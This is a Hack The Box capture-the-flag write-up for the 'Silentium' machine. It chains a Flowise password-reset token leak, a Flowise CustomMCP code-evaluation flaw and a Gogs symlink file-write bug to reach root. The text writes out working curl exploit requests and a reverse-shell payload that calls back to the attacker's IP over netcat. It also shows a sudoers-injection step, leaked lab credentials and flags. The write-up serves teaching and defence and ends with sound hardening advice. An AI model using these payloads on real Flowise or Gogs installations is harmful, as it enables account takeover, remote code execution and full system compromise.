# Silentium — Hack The Box Writeup

| | |
|---|---|
| **Machine** | Silentium |
| **OS** | Linux (Ubuntu 24.04.4 LTS) |
| **Difficulty** | Easy |
| **Hostname** | `silentium.htb` |
| **Target IP** | `10.129.33.241` |
| **Key CVEs** | CVE-2025-58434, CVE-2025-59528, CVE-2025-8110 |

> Performed in an authorized Hack The Box lab environment. Flags below are from a personal session — redact them if you publish this writeup publicly.

---

## Summary

The attack chain moves through three chained vulnerabilities:

1. **CVE-2025-58434** — an unauthenticated Flowise password-reset token leak gives admin account takeover.
2. **CVE-2025-59528** — an authenticated Flowise *CustomMCP* code-evaluation flaw yields RCE inside a Docker container.
3. **CVE-2025-8110** — a Gogs symlink arbitrary-file-write (with Gogs running as root) is used to drop a sudoers rule and escalate to root.

Lateral movement from the container to the host happens via credentials leaked in container environment variables, reused over SSH.

---

## 1. Enumeration

### Port scan

```bash
nmap -sC -sV -p- --min-rate 5000 10.129.33.241 -oN nmap.txt
```

Only two ports are open:

```
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Silentium | Institutional Capital & Lending Solutions
```

Port 80 redirects to `silentium.htb`, so add it to your hosts file:

```bash
echo "10.129.33.241 silentium.htb" | sudo tee -a /etc/hosts
```

### Virtual host discovery

```bash
gobuster vhost -u http://silentium.htb \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  --append-domain -t 5 --timeout 30s
```

This reveals:

```
staging.silentium.htb   Status: 200 [Size: 3142]
```

> Tip: if you get a flood of `timeout occurred during the request` errors, lower the thread count (`-t 5`) and raise `--timeout`. HTB boxes are small VMs behind a VPN and can't keep up with 10+ parallel requests.

Add the staging vhost too:

```bash
echo "10.129.33.241 staging.silentium.htb" | sudo tee -a /etc/hosts
```

`staging.silentium.htb` hosts **Flowise AI 3.0.5**.

### Finding the username

The main corporate site (`http://silentium.htb`) has a **Team / Leadership** section listing employees:

- Marcus Thorne — Managing Director
- **Ben — Head of Financial Systems**

"Ben" listed with only a first name is the breadcrumb. Following the standard `firstname@domain` convention gives the candidate account:

```
ben@silentium.htb
```

---

## 2. Initial Access — CVE-2025-58434 (Flowise Password Reset Token Leak)

Flowise ≤ 3.0.5 has an unauthenticated password-reset flaw (`CWE-306`, CVSS 9.8). The `forgot-password` endpoint returns the password-reset `tempToken` **directly in the HTTP response** instead of emailing it. You never need access to the victim's inbox.

### Step 1 — Leak the token

```bash
curl -i -X POST http://staging.silentium.htb/api/v1/account/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"user":{"email":"ben@silentium.htb"}}'
```

Response (truncated):

```json
{"user":{"id":"e26c9d6c-...","name":"admin","email":"ben@silentium.htb",
"credential":"$2a$05$...","tempToken":"vUGc9gVdmmmQk5h58K2OGk8ipcwCjwoaanb72aieFNA9Yo6cZlpMczyx5oS3G0Oq",
"tokenExpiry":"2026-06-20T18:51:48.986Z","status":"active",...}}
```

The fact that it returns a user object (and not "user not found") also confirms `ben@silentium.htb` is a valid account.

### Step 2 — Reset the password

The reset endpoint expects the payload nested under `user` **and** including the email so the DB lookup succeeds. A flat payload (or one missing the email) fails with `Transaction is not started yet...` because the user lookup never happens and Gogs tries to roll back a transaction it never opened.

The token is short-lived, so chain the two calls quickly:

```bash
curl -i -X POST http://staging.silentium.htb/api/v1/account/reset-password \
  -H "Content-Type: application/json" \
  -d '{"user":{"email":"ben@silentium.htb","tempToken":"<FRESH_TOKEN>","password":"Hacked123!"}}'
```

A successful response returns the user object with `"tempToken":""` and `"tokenExpiry":null` — the token was consumed and the password is now `Hacked123!`.

Log into the Flowise dashboard at `http://staging.silentium.htb` as `ben@silentium.htb` / `Hacked123!`.

---

## 3. RCE — CVE-2025-59528 (Flowise CustomMCP Code Evaluation)

Once authenticated as admin, the `/api/v1/node-load-method/customMCP` endpoint evaluates the `mcpServerConfig` string inside the Node.js runtime without sandboxing. An Immediately-Invoked Function Expression (IIFE) lets you execute arbitrary commands.

Grab the API key (or JWT bearer) from the dashboard settings, then:

**Start a listener:**

```bash
sudo nc -lvnp 443
```

**Fire the payload** (substitute your VPN IP from `ip a show tun0`):

```bash
curl -s -X POST http://staging.silentium.htb/api/v1/node-load-method/customMCP \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer <API_KEY>" \
  -d '{"loadMethod":"listActions","inputs":{"mcpServerConfig":"({x:(()=>{process.mainModule.require(\"child_process\").exec(\"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.17.113 443 >/tmp/f\");return 1;})()})"}}'
```

The curl returns `[{"label":"No Available Actions",...}]` — that's expected. The IIFE executes as a side effect during config parsing, and the reverse shell lands on your listener.

```
connect to [10.10.17.113] from (UNKNOWN) [10.129.33.241] 35589
/ #
```

You land as **root inside the Flowise Docker container** (Alpine-based).

---

## 4. Container Escape — Environment Variable Credential Leak

Inside the container, dump the environment:

```sh
env
```

Notable leaked values:

```
FLOWISE_USERNAME=ben
FLOWISE_PASSWORD=F1l3_d0ck3r
SMTP_PASSWORD=r04D!!_R4ge
SENDER_EMAIL=ben@silentium.htb
JWT_AUTH_TOKEN_SECRET=AABBCCDD...
```

The container credentials are reused on the host. SSH in as `ben`:

```bash
ssh ben@silentium.htb
# password: F1l3_d0ck3r
```

### User flag

```bash
cat ~/user.txt
# 7bb35e6c2420b07f16fffed6f3e0df89
```

---

## 5. Privilege Escalation — CVE-2025-8110 (Gogs Symlink Arbitrary Write)

### Enumeration

```bash
ss -tlnp
ps -eo user,pid,cmd | grep -i gogs
```

Findings:

- `127.0.0.1:3000` → **Flowise** (a second instance, docker-proxied; serves an SPA that returns its `index.html` for unknown paths)
- `127.0.0.1:3001` → **Gogs**, and the process runs as **root**:

```
root  1506  /opt/gogs/gogs/gogs web
```

> Gotcha: a `git clone` against port **3000** fails with `info/refs not valid: is this a git repository?` because that port is Flowise returning HTML, not Gogs. Use **3001**.

Gogs ≤ 0.13.0 is vulnerable to **CVE-2025-8110**: the content-update API follows symlinks committed to a repo, so updating a symlinked path writes through it to an arbitrary location — as the (root) Gogs process.

### Set up the tunnel and register

Forward the Gogs web UI to your attacking box (run on Kali):

```bash
ssh -L 8080:127.0.0.1:3001 ben@silentium.htb
```

Browse `http://127.0.0.1:8080`, **register a user**, then **User Settings → Applications → Generate New Token** (copy it once — it's only shown once). Create and initialize a repository.

### Plant the malicious symlink

The git/curl work can be done directly on the host (Gogs is local on `:3001`). Replace the username/repo/password with your own:

```bash
git config --global user.email "x@x.com"
git config --global user.name "x"

git clone http://haems:12345678@127.0.0.1:3001/haems/pwn.git
cd pwn
ln -s /etc/sudoers.d/ben malicious_link
git add malicious_link
git commit -m "x"
git push origin master
```

The push creates the symlink as a `120000` (symlink) git object pointing at `/etc/sudoers.d/ben`.

### Trigger the write

Encode the sudoers rule (the trailing newline matters for parsing):

```bash
printf 'ben ALL=(ALL) NOPASSWD: ALL\n' | base64
# YmVuIEFMTD0oQUxMKSBOT1BBU1NXRDogQUxMCg==
```

PUT new content to the symlinked path — Gogs follows it and writes to `/etc/sudoers.d/ben` as root:

```bash
curl -X PUT http://127.0.0.1:3001/api/v1/repos/haems/pwn/contents/malicious_link \
  -H "Authorization: token 1243bb0f16a0989b52772661c513151b7bc30302" \
  -H "Content-Type: application/json" \
  -d '{"message":"x","content":"YmVuIEFMTD0oQUxMKSBOT1BBU1NXRDogQUxMCg=="}'
```

Success response confirms the symlink target:

```json
{"content":{"type":"symlink","target":"/etc/sudoers.d/ben","size":18,...}}
```

### Root

```bash
sudo id
# uid=0(root) gid=0(root) groups=0(root)

sudo cat /root/root.txt
# d6d38d8917330728a4f379b9fba4a856
```

The `NOPASSWD` rule means `sudo` never prompts. **Machine owned.**

---

## Flags

| Flag | Value |
|---|---|
| User | `7bb35e6c2420b07f16fffed6f3e0df89` |
| Root | `d6d38d8917330728a4f379b9fba4a856` |

---

## Credentials Collected

| Service | Username | Secret |
|---|---|---|
| Flowise (reset) | `ben@silentium.htb` | `Hacked123!` (attacker-set) |
| Container env | `ben` | `F1l3_d0ck3r` |
| SMTP | `test` | `r04D!!_R4ge` |

---

## Key Takeaways

- **Don't return secrets in API responses.** CVE-2025-58434 is a textbook case — reset tokens must be delivered only via the registered email channel, never echoed back to the caller.
- **Never `eval` user-controlled config.** The CustomMCP RCE is unsandboxed evaluation of attacker input in the Node runtime.
- **Container env vars are not a secret store.** Anyone with code execution in the container reads them instantly; the host SSH password sat in plaintext in `env`.
- **Don't run network services as root.** Gogs as root turned a file-write bug into a full root compromise.
- **Operational note:** placeholders like `<LHOST>`, `<TOKEN>`, and `<BASE64>` in commands are fill-in slots — never paste them literally. Several steps here failed purely from un-substituted placeholders.

---

## CVE References

- **CVE-2025-58434** — Flowise unauthenticated password-reset token disclosure (GHSA-wgpv-6j63-x5ph). Fixed in 3.0.6.
- **CVE-2025-59528** — Flowise CustomMCP insecure code evaluation → RCE.
- **CVE-2025-8110** — Gogs symlink arbitrary file write.

## Tools Used

`nmap`, `gobuster`, `curl`, `git`, `netcat`, `ssh`
